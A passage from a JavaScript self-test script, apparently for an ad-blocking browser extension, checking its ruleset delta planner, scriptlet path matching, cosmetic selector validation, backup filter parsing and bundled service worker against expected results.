            fail(`clipboard guard under a page-declared Map: installed=${now.installed} blocked=${now.blocked} passed=${now.passed}`);
        } else if ( control.threw !== 'proxyApplyFn.isCtor.has is not a function' ) {
            fail(`page-Map negative control did not reproduce the bank error: ${JSON.stringify(control)}`);
        } else {
            note('clipboard guard under a page-declared Map: traps install and block; unfixed control throws as the bank page did');
        }
    }

    // --- static delta planner (src/lib/delta-plan.js) -------------------------
    {
        const rules = (n, type = 'block') => Array.from({ length: n }, () => ({ action: { type } }));
        const ids = n => Array.from({ length: n }, (_, i) => i + 1);
        const countUnsafe = rs => rs.filter(r => SAFE_ACTIONS.has(r.action.type) === false).length;
        const limits = { additions: 6000, unsafe: 5, disabled: 5000 };
        const diff = (token, adds, dis, type) => ({ token, rulesetId: token, additions: rules(adds, type), disableRuleIds: ids(dis) });
        // The 2026-10-08 shape: a list with a huge diff ahead of small ones.
        const diffs = [
            diff('huge', 13831, 53),
            diff('small', 14, 19),
            diff('mid', 3900, 10),
            diff('grow', 4500, 7),
            diff('phish', 10, 5001),
            diff('redir', 10, 0, 'redirect'),
        ];
        const applied = {
            grow: { rulesetId: 'grow', additions: rules(300), disableRuleIds: ids(4) },
            idle: { rulesetId: 'idle', additions: rules(20), disableRuleIds: ids(2) },
        };
        const { next, mode } = planStaticDeltas(diffs, applied, limits, countUnsafe);
        const want = { huge: 'baseline', small: 'updated', mid: 'updated', grow: 'previous update', phish: 'baseline', redir: 'baseline', idle: 'previous update' };
        const wrong = Object.keys(want).filter(t => mode[t] !== want[t]).map(t => `${t}=${mode[t]} (want ${want[t]})`);
        const inPlan = Object.keys(next).sort().join(',');
        const problemsNow = planProblems(next, diffs, applied, limits, countUnsafe);
        // Negative control: the pre-1.0.12 updater switched off every list's
        // removals but installed only the first 6,000 additions in list order.
        let left = limits.additions;
        const old = {};
        for ( const d of diffs ) {
            const take = Math.max(0, Math.min(left, d.additions.length));
            left -= take;
            old[d.token] = { rulesetId: d.rulesetId, additions: d.additions.slice(0, take), disableRuleIds: d.disableRuleIds };
        }
        const oldProblems = planProblems(old, diffs, {}, limits, countUnsafe);
        const shrunk = planStaticDeltas([], applied, { additions: 10, unsafe: 5, disabled: 5000 }, countUnsafe);
        if ( wrong.length !== 0 ) {
            fail(`delta planner: ${wrong.join(', ')}`);
        } else if ( inPlan !== 'grow,idle,mid,small' || next.grow !== applied.grow ) {
            fail(`delta planner: plan holds ${inPlan}, want grow(previous),idle,mid,small`);
        } else if ( problemsNow.length !== 0 ) {
            fail(`delta planner: its own plan fails the invariant: ${problemsNow.join('; ')}`);
        } else if ( oldProblems.some(p => p.startsWith('small:')) === false ) {
            fail('delta planner invariant does not catch the pre-1.0.12 half-applied update (negative control)');
        } else if ( shrunk.mode.idle !== 'baseline' || shrunk.next.idle !== undefined ) {
            fail('delta planner keeps an update in force that no longer fits');
        } else {
            note(`static delta planner: whole-list updates, smallest first, quotas held; old half-applied plan flagged (${oldProblems.length} problems)`);
        }
    }

    // --- uBO 1.77.2: Optimizely history wrapper lifecycle -----------------
    {
        const source = readFileSync(resolve(DIST, 'web_accessible_resources', 'optimizely.js'), 'utf-8');
        try {
            const result = optimizelyUnderHistoryWrapper(source);
            const expected = { native: 8, external: 8, notifications: 4 };
            if ( JSON.stringify(result) !== JSON.stringify(expected) ) {
                fail(`Optimizely URL-change lifecycle: ${JSON.stringify(result)}`);
            } else {
                note('Optimizely URL-change lifecycle: resubscription under another history wrapper has no recursion or duplicate notifications');
            }
        } catch (reason) {
            fail(`Optimizely URL-change lifecycle: ${reason.message}`);
        }
    }

    // --- uBO 1.76.6: scriptlet hostname/path targets -----------------------
    {
        const text = [
            'example.com/path##+js(set-constant, pathMarker, 1)',
            'example.com,~example.com/private##+js(set-constant, otherMarker, 1)',
        ].join('\n');
        const compiled = await dnrRulesetFromRawLists([ { name: 'path-fixture', text } ], DNR_OPTIONS);
        const details = Array.from(compiled.scriptlet?.values() ?? []);
        const pathAccepted = details.some(d => d.matches?.includes('example.com/path'));
        const exclusionAccepted = details.some(d => d.excludeMatches?.includes('example.com/private'));
        const exclusion = compileScriptletTarget('example.com/private');
        const hosts = [ 'sub.example.com', 'example.com', 'com' ];
        if ( pathAccepted === false || exclusionAccepted === false ) {
            fail('scriptlet path parser: hostname/path or its exclusion was discarded');
        } else if ( matchesScriptletTarget(exclusion, hosts, '/private/a') !== true ||
                    matchesScriptletTarget(exclusion, hosts, '/public') !== false ) {
            fail('scriptlet path exclusions do not distinguish matching and unrelated paths');
        } else {
            note('scriptlet path parser: literal paths and exclusions compile and match only their path');
        }

        const table = {
            'example.com/path': [ [ 'literal' ] ],
            'example.com/视频': [ [ 'unicode' ] ],
            '/^regex\\.example\\/watch/': [ [ 'regex-path' ] ],
            '/^regex\\.example$/': [ [ 'host-regex' ] ],
            'example.com': [ [ 'hostname' ] ],
            'example.*': [ [ 'entity' ] ],
            '*': [ [ 'generic' ] ],
            '/[/': [ [ 'invalid' ] ],
        };
        const cases = [
            [ 'example.com', '/path/a', [ 'entity', 'generic', 'hostname', 'literal' ] ],
            [ 'sub.example.com', '/path', [ 'entity', 'generic', 'hostname', 'literal' ] ],
            [ 'example.com', '/else', [ 'entity', 'generic', 'hostname' ] ],
            [ 'example.com', '/Path', [ 'entity', 'generic', 'hostname' ] ],
            [ 'badexample.com', '/path', [ 'generic' ] ],
            [ 'regex.example', '/watch/a', [ 'generic', 'host-regex', 'regex-path' ] ],
            [ 'sub.regex.example', '/else', [ 'generic', 'host-regex' ] ],
            [ 'example.com', '/视频', [ 'entity', 'generic', 'hostname', 'unicode' ] ],
        ];
        const sources = [ emitLookupFile('MAIN', buildTable(table)), userScriptCode('MAIN', table) ];
        const wrong = [];
        for ( const [ index, source ] of sources.entries() ) {
            if ( Array.from(source).some(c => c.charCodeAt(0) > 255) ) {
                wrong.push(`lookup ${index} emitted two-byte page code`);
            }
            for ( const [ host, path, expected ] of cases ) {
                if ( JSON.stringify(lookupCalls(source, host, path)) !== JSON.stringify(expected) ) {
                    wrong.push(`lookup ${index} failed ${host}${path}`);
                }
            }
        }
        if ( wrong.length !== 0 ) {
            fail(`scriptlet path lookup: ${wrong.join('; ')}`);
        } else {
            note(`scriptlet path lookup: packaged and My filters pass ${cases.length} cases each, including regex paths and hostname boundaries`);
        }
    }

    // --- uBO 1.76.4: a non-leading type selector needs a combinator ----------
    {
        const parser = new AstFilterParser();
        const valid = [ 'span.ad', '.ad span', '.ad > span', 'span + div', 'div:not(.paid) > span' ];
        // The unpatched npm core accepted all three, including silently turning
        // the last into the unrelated class selector ".adspan".
        const invalid = [ '[data-ad]div', 'div:not(.paid)span', '.ad/**/span' ];
        const wrong = [];
        for ( const [ selectors, expected ] of [ [ valid, true ], [ invalid, false ] ] ) {
            for ( const selector of selectors ) {
                const out = {};
                if ( parser.selectorCompiler.compile(selector, out) !== expected ) {
                    wrong.push(`${JSON.stringify(selector)} should ${expected ? 'compile' : 'be rejected'}`);
                }
            }
        }
        if ( wrong.length !== 0 ) {
            fail(`cosmetic selector guard: ${wrong.join('; ')}`);
        } else {
            note(`cosmetic selector guard: ${valid.length} valid selectors compile, ${invalid.length} invalid non-leading types rejected`);
        }
    }

    // --- "My filters" in a backup: uBO 1.76 writes lines, older versions text --
    {
        const lines = [ '! mine', 'example.com##.ad', '' ];
        const asText = lines.join('\n');
        let refused = false;
        try { userFiltersText({ a: 1 }, 'self-test'); } catch { refused = true; }
        // Negative control: the pre-1.76 readers called .split on the value.
        let oldThrew = false;
        try { lines.split('\n'); } catch { oldThrew = true; }
        if ( userFiltersText(lines, 'self-test') !== asText ) {
            fail('backup userFilters: a 1.76 array is not joined back into the text uBO restores');
        } else if ( userFiltersText(asText, 'self-test') !== asText ) {
            fail('backup userFilters: a pre-1.76 string is changed');
        } else if ( refused === false ) {
            fail('backup userFilters: a value that is neither text nor lines is accepted');
        } else if ( oldThrew === false ) {
            fail('backup userFilters negative control: string-only code did not fail on a 1.76 array');
        } else {
            note('backup userFilters: 1.76 line arrays and older text both read; other shapes refused; old reader fails on 1.76');
        }
    }

    // --- USER-origin cosmetic CSS injection ---------------------------------
    {
        const swSrc = readFileSync(resolve(DIST, 'background.js'), 'utf-8');
        const contentSrc = readFileSync(resolve(DIST, 'content.js'), 'utf-8');
        const genericSrc = readFileSync(resolve(DIST, 'generic.js'), 'utf-8');
        const userOriginCount = (swSrc.match(/origin:\s*['"]USER['"]/g) ?? []).length;
        if ( userOriginCount < 3 || swSrc.includes('data/cosmetic/generic-high.css') === false ||
             contentSrc.includes("what: 'insertCSS'") === false ||
             genericSrc.includes('shutdownWindowMs = 300000') === false ) {
            fail(`USER-origin cosmetic CSS invariant broken (origin:USER sites=${userOriginCount})`);
        } else {
            note(`USER-origin cosmetic CSS: ${userOriginCount} insertCSS USER sites (specific, generic-high.css, dynamic/procedural) + MV2 surveyor window`);
        }
    }

    // --- service worker bundle ---------------------------------------------
    const sw = resolve(DIST, 'background.js');
    const swSrc = readFileSync(sw, 'utf-8');
    // A bare import surviving the bundle would break the worker at load.
    if ( /^\s*import\s.+\sfrom\s+['"][^.\/]/m.test(swSrc) ) {
        fail('background.js still contains a bare module specifier -- bundling did not inline it');
    }
    note(`background.js: ${(statSync(sw).size / 1024).toFixed(0)} KiB bundled`);

    report();
}

function report() {
    console.log();
    for ( const n of notes ) { console.log(`  ok   ${n}`); }
    console.log();
    if ( problems.length === 0 ) {
        console.log(`PASS -- ${notes.length} checks, no problems found.`);
        return;
    }
    console.log(`FAIL -- ${problems.length} problem(s):`);
    for ( const p of problems ) { console.log(`  !!   ${p}`); }
    process.exitCode = 1;
}

main().catch(reason => {
    console.error('VERIFY FAILED:', reason.stack ?? reason);
    process.exitCode = 1;
});
